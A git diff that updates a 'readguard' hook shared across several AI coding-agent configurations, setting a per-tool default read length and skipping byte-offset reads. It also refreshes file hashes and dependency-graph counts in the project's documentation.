@@ -105,13 +105,13 @@ function shellReadTargets(cmd, cwd) {
 }
 
 /** A read tool's target: 1-based `start` plus `limit` lines, or an explicit `end`. */
-function toolReadTarget(file, cwd, start, limit, end) {
+function toolReadTarget(file, cwd, start, limit, end, defaultLimit = READ_TOOL_DEFAULT_LIMIT) {
   if (typeof file !== "string" || !file) return [];
   const s = Number.isInteger(start) && start > 0 ? start : 1;
   const e =
     Number.isInteger(end) && end >= s
       ? end
-      : s + (Number.isInteger(limit) && limit > 0 ? limit : READ_TOOL_DEFAULT_LIMIT) - 1;
+      : s + (Number.isInteger(limit) && limit > 0 ? limit : defaultLimit) - 1;
   return [{ file: path.resolve(cwd, file), start: s, end: e }];
 }
 
diff --git a/.bkit/core/hooks/readguard-payload.js b/.bkit/core/hooks/readguard-payload.js
index 6f2e5ee46..3cefc8033 100644
--- a/.bkit/core/hooks/readguard-payload.js
+++ b/.bkit/core/hooks/readguard-payload.js
@@ -51,6 +51,7 @@ function bkitReadguard(payload) {
 
   let targets = [];
   if (READ_TOOLS.has(tool)) {
+    if ((intOrUndefined(input.ByteOffset) ?? 0) > 0) return null;
     const file =
       input.file_path ??
       input.path ??
@@ -64,6 +65,7 @@ function bkitReadguard(payload) {
       intOrUndefined(input.offset ?? input.StartLine),
       intOrUndefined(input.limit),
       intOrUndefined(input.EndLine),
+      tool === "read_file" ? 800 : READ_TOOL_DEFAULT_LIMIT,
     );
   } else if (SHELL_TOOLS.has(tool)) {
     targets = shellReadTargets(shellCommand(input), cwd);
diff --git a/.bkit/version b/.bkit/version
index 2c2b89bbc..f223974ba 100644
--- a/.bkit/version
+++ b/.bkit/version
@@ -225,10 +225,10 @@
     ".opencode/plugin/bkit-gateguard.js": "6b948b4d90646d49ae0357661d2212787bfd988ae42ca3fbb30a191bca7167e7",
     ".bkit/LICENSE.md": "0f5bd484047aa5f52e72294e8bde1df900e4b4a71dba2e82866e766d17db1522",
     "GEMINI.md": "7edc7f01e24ebe30e5a2fbb739b70dcd730a16fb05a488ff6958c65afd5ab82d",
-    ".claude/hooks/bkit-readguard.cjs": "77b84f3bcbedbc2ef42aa2d835fd524b96d299a16c99cad82708cea105874cc3",
-    ".cursor/hooks/bkit-readguard.cjs": "07573391d8c1e4c379b0c110fcfad269cffbfbf10128972666f20f3538d827c4",
-    ".opencode/plugin/bkit-readguard.js": "1fb13f6da6ae0441f4222e55ef580610e0d9c7b42960bb10da260cbef3a5d454",
-    ".codex/hooks/bkit-readguard.cjs": "6d62f644f6274c25f361be2d5b49fb01c1c642c0311c20de51da5be39c6d7f65",
+    ".claude/hooks/bkit-readguard.cjs": "ac1cf553855d33be75e93d9ddcadcde9c9723bba3945b4b5ef2e757f6f8c28d9",
+    ".cursor/hooks/bkit-readguard.cjs": "ee78be76b12fac605b297794b6fa94197c626222de1096c74612017b2827e8aa",
+    ".opencode/plugin/bkit-readguard.js": "690fcf32b233527cae85d4c12d761df080b4843562bfb2f17c4a31e5c4a6f555",
+    ".codex/hooks/bkit-readguard.cjs": "c6a531a9b82ce0576f6e149d661c824a4c281a0cebf3f273d90014ccbca7d4fd",
     ".bkit/pipeline.md": "d7111f2e7b4b082b5e7a4d94bddb02ea6411bb92ba600cc0771d82034008bb27",
     ".claude/agents/bkit-debug-failure-reproduce.md": "b2057c4cf50005d51a6fcf3ade0b62ba31697a9e647d13b093dbb7f26ef749cd",
     ".cursor/agents/bkit-debug-failure-reproduce.md": "151b843f25fdf27b9f10ea5d13d31cac891d9994d32851fae5cd2c2381092bb9",
diff --git a/.claude/hooks/bkit-readguard.cjs b/.claude/hooks/bkit-readguard.cjs
index d610d2cbb..75a3a2a8d 100644
--- a/.claude/hooks/bkit-readguard.cjs
+++ b/.claude/hooks/bkit-readguard.cjs
@@ -146,13 +146,13 @@ function shellReadTargets(cmd, cwd) {
 }
 
 /** A read tool's target: 1-based `start` plus `limit` lines, or an explicit `end`. */
-function toolReadTarget(file, cwd, start, limit, end) {
+function toolReadTarget(file, cwd, start, limit, end, defaultLimit = READ_TOOL_DEFAULT_LIMIT) {
   if (typeof file !== "string" || !file) return [];
   const s = Number.isInteger(start) && start > 0 ? start : 1;
   const e =
     Number.isInteger(end) && end >= s
       ? end
-      : s + (Number.isInteger(limit) && limit > 0 ? limit : READ_TOOL_DEFAULT_LIMIT) - 1;
+      : s + (Number.isInteger(limit) && limit > 0 ? limit : defaultLimit) - 1;
   return [{ file: path.resolve(cwd, file), start: s, end: e }];
 }
 
@@ -371,6 +371,7 @@ function bkitReadguard(payload) {
 
   let targets = [];
   if (READ_TOOLS.has(tool)) {
+    if ((intOrUndefined(input.ByteOffset) ?? 0) > 0) return null;
     const file =
       input.file_path ??
       input.path ??
@@ -384,6 +385,7 @@ function bkitReadguard(payload) {
       intOrUndefined(input.offset ?? input.StartLine),
       intOrUndefined(input.limit),
       intOrUndefined(input.EndLine),
+      tool === "read_file" ? 800 : READ_TOOL_DEFAULT_LIMIT,
     );
   } else if (SHELL_TOOLS.has(tool)) {
     targets = shellReadTargets(shellCommand(input), cwd);
diff --git a/.codex/hooks/bkit-readguard.cjs b/.codex/hooks/bkit-readguard.cjs
index 407aeb040..6d08f26b2 100644
--- a/.codex/hooks/bkit-readguard.cjs
+++ b/.codex/hooks/bkit-readguard.cjs
@@ -144,13 +144,13 @@ function shellReadTargets(cmd, cwd) {
 }
 
 /** A read tool's target: 1-based `start` plus `limit` lines, or an explicit `end`. */
-function toolReadTarget(file, cwd, start, limit, end) {
+function toolReadTarget(file, cwd, start, limit, end, defaultLimit = READ_TOOL_DEFAULT_LIMIT) {
   if (typeof file !== "string" || !file) return [];
   const s = Number.isInteger(start) && start > 0 ? start : 1;
   const e =
     Number.isInteger(end) && end >= s
       ? end
-      : s + (Number.isInteger(limit) && limit > 0 ? limit : READ_TOOL_DEFAULT_LIMIT) - 1;
+      : s + (Number.isInteger(limit) && limit > 0 ? limit : defaultLimit) - 1;
   return [{ file: path.resolve(cwd, file), start: s, end: e }];
 }
 
@@ -369,6 +369,7 @@ function bkitReadguard(payload) {
 
   let targets = [];
   if (READ_TOOLS.has(tool)) {
+    if ((intOrUndefined(input.ByteOffset) ?? 0) > 0) return null;
     const file =
       input.file_path ??
       input.path ??
@@ -382,6 +383,7 @@ function bkitReadguard(payload) {
       intOrUndefined(input.offset ?? input.StartLine),
       intOrUndefined(input.limit),
       intOrUndefined(input.EndLine),
+      tool === "read_file" ? 800 : READ_TOOL_DEFAULT_LIMIT,
     );
   } else if (SHELL_TOOLS.has(tool)) {
     targets = shellReadTargets(shellCommand(input), cwd);
diff --git a/.cursor/hooks/bkit-readguard.cjs b/.cursor/hooks/bkit-readguard.cjs
index e27f20e5e..3695c6e3c 100644
--- a/.cursor/hooks/bkit-readguard.cjs
+++ b/.cursor/hooks/bkit-readguard.cjs
@@ -144,13 +144,13 @@ function shellReadTargets(cmd, cwd) {
 }
 
 /** A read tool's target: 1-based `start` plus `limit` lines, or an explicit `end`. */
-function toolReadTarget(file, cwd, start, limit, end) {
+function toolReadTarget(file, cwd, start, limit, end, defaultLimit = READ_TOOL_DEFAULT_LIMIT) {
   if (typeof file !== "string" || !file) return [];
   const s = Number.isInteger(start) && start > 0 ? start : 1;
   const e =
     Number.isInteger(end) && end >= s
       ? end
-      : s + (Number.isInteger(limit) && limit > 0 ? limit : READ_TOOL_DEFAULT_LIMIT) - 1;
+      : s + (Number.isInteger(limit) && limit > 0 ? limit : defaultLimit) - 1;
   return [{ file: path.resolve(cwd, file), start: s, end: e }];
 }
 
@@ -369,6 +369,7 @@ function bkitReadguard(payload) {
 
   let targets = [];
   if (READ_TOOLS.has(tool)) {
+    if ((intOrUndefined(input.ByteOffset) ?? 0) > 0) return null;
     const file =
       input.file_path ??
       input.path ??
@@ -382,6 +383,7 @@ function bkitReadguard(payload) {
       intOrUndefined(input.offset ?? input.StartLine),
       intOrUndefined(input.limit),
       intOrUndefined(input.EndLine),
+      tool === "read_file" ? 800 : READ_TOOL_DEFAULT_LIMIT,
     );
   } else if (SHELL_TOOLS.has(tool)) {
     targets = shellReadTargets(shellCommand(input), cwd);
diff --git a/.opencode/plugin/bkit-readguard.js b/.opencode/plugin/bkit-readguard.js
index 8b70c4795..0bd5e114a 100644
--- a/.opencode/plugin/bkit-readguard.js
+++ b/.opencode/plugin/bkit-readguard.js
@@ -148,13 +148,13 @@ function shellReadTargets(cmd, cwd) {
 }
 
 /** A read tool's target: 1-based `start` plus `limit` lines, or an explicit `end`. */
-function toolReadTarget(file, cwd, start, limit, end) {
+function toolReadTarget(file, cwd, start, limit, end, defaultLimit = READ_TOOL_DEFAULT_LIMIT) {
   if (typeof file !== "string" || !file) return [];
   const s = Number.isInteger(start) && start > 0 ? start : 1;
   const e =
     Number.isInteger(end) && end >= s
       ? end
-      : s + (Number.isInteger(limit) && limit > 0 ? limit : READ_TOOL_DEFAULT_LIMIT) - 1;
+      : s + (Number.isInteger(limit) && limit > 0 ? limit : defaultLimit) - 1;
   return [{ file: path.resolve(cwd, file), start: s, end: e }];
 }
 
diff --git a/DETAILS.md b/DETAILS.md
index 14a4dfc4c..c251f45ef 100644
--- a/DETAILS.md
+++ b/DETAILS.md
@@ -350,7 +350,7 @@ flowchart LR
     n_bkit_core_engine_commands["commands<br/>2058 symbols · 59 files"]
     n_bkit_core_engine_install["install<br/>382 symbols · 21 files"]
     n_bkit_core_engine_ledgers["ledgers<br/>246 symbols · 6 files"]
-    n_bkit_core_engine_render["render<br/>63 symbols · 4 files"]
+    n_bkit_core_engine_render["render<br/>66 symbols · 4 files"]
     n_bkit_core_engine_shared["shared<br/>159 symbols · 13 files<br/>1 open finding"]
   end
   nscripts_harvest["scripts/harvest<br/>210 symbols · 2 files"]
@@ -361,7 +361,7 @@ flowchart LR
   n_bkit_core_engine_checks -->|147| n_bkit_core_engine_shared
   n_bkit_core_engine_commands -->|89| n_bkit_core_engine_checks
   n_bkit_core_engine_checks -->|83| n_bkit_core_engine_install
-  n_bkit_core_engine_install -->|64| n_bkit_core_engine_render
+  n_bkit_core_engine_install -->|66| n_bkit_core_engine_render
   n_bkit_core_engine_commands -->|42| n_bkit_core_engine_render
   n_bkit_core_engine_cli -->|35| n_bkit_core_engine_commands
   n_bkit_core_engine_ledgers -->|20| n_bkit_core_engine_shared
diff --git a/docs/capabilities.md b/docs/capabilities.md
index 33a42ab6c..7de118892 100644
--- a/docs/capabilities.md
+++ b/docs/capabilities.md
@@ -129,7 +129,7 @@ flowchart LR
     n_bkit_core_engine_commands["commands<br/>2058 symbols · 59 files"]
     n_bkit_core_engine_install["install<br/>382 symbols · 21 files"]
     n_bkit_core_engine_ledgers["ledgers<br/>246 symbols · 6 files"]
-    n_bkit_core_engine_render["render<br/>63 symbols · 4 files"]
+    n_bkit_core_engine_render["render<br/>66 symbols · 4 files"]
     n_bkit_core_engine_shared["shared<br/>159 symbols · 13 files<br/>1 open finding"]
   end
   nscripts_harvest["scripts/harvest<br/>210 symbols · 2 files"]
@@ -140,7 +140,7 @@ flowchart LR
   n_bkit_core_engine_checks -->|147| n_bkit_core_engine_shared
   n_bkit_core_engine_commands -->|89| n_bkit_core_engine_checks
   n_bkit_core_engine_checks -->|83| n_bkit_core_engine_install
-  n_bkit_core_engine_install -->|64| n_bkit_core_engine_render
+  n_bkit_core_engine_install -->|66| n_bkit_core_engine_render
   n_bkit_core_engine_commands -->|42| n_bkit_core_engine_render
   n_bkit_core_engine_cli -->|35| n_bkit_core_engine_commands
   n_bkit_core_engine_ledgers -->|20| n_bkit_core_engine_shared
@@ -326,7 +326,7 @@ flowchart LR
       n_bkit_core_engine_ledgers_status["status<br/>88 symbols · 1 files"]
     end
     subgraph gn_bkit_core_engine_render[".bkit/core/engine/render"]
-      n_bkit_core_engine_render_hosts["hosts<br/>29 symbols · 1 files"]
+      n_bkit_core_engine_render_hosts["hosts<br/>32 symbols · 1 files"]
       n_bkit_core_engine_render_models["models<br/>19 symbols · 1 files"]
     end
     subgraph gn_bkit_core_engine_shared[".bkit/core/engine/shared"]
@@ -538,6 +538,7 @@ flowchart LR
   n_bkit_core_engine_commands_workflow_summary -->|7| n_bkit_core_engine_commands_workflow_plans
   n_bkit_core_engine_commands_workflow_workflows -->|7| n_bkit_core_engine_commands_workflow_summary
   n_bkit_core_engine_commands_workflow_worktrees -->|7| n_bkit_core_engine_ledgers_telemetry
+  n_bkit_core_engine_install_modules_codex -->|7| n_bkit_core_engine_render_hosts
   n_bkit_core_engine_install_modules_core -->|7| n_bkit_core_engine_install_template_copies
   n_bkit_core_engine_install_modules_cursor -->|7| n_bkit_core_engine_install_write
   n_bkit_core_engine_install_modules_cursor -->|7| n_bkit_core_engine_render_hosts
@@ -927,6 +928,7 @@ flowchart LR
   linkStyle 233 stroke:#59636e80,stroke-width:2px
   linkStyle 234 stroke:#59636e80,stroke-width:2px
   linkStyle 235 stroke:#59636e80,stroke-width:2px
+  linkStyle 236 stroke:#59636e80,stroke-width:2px
 ```
 
 <!-- graphify:end -->
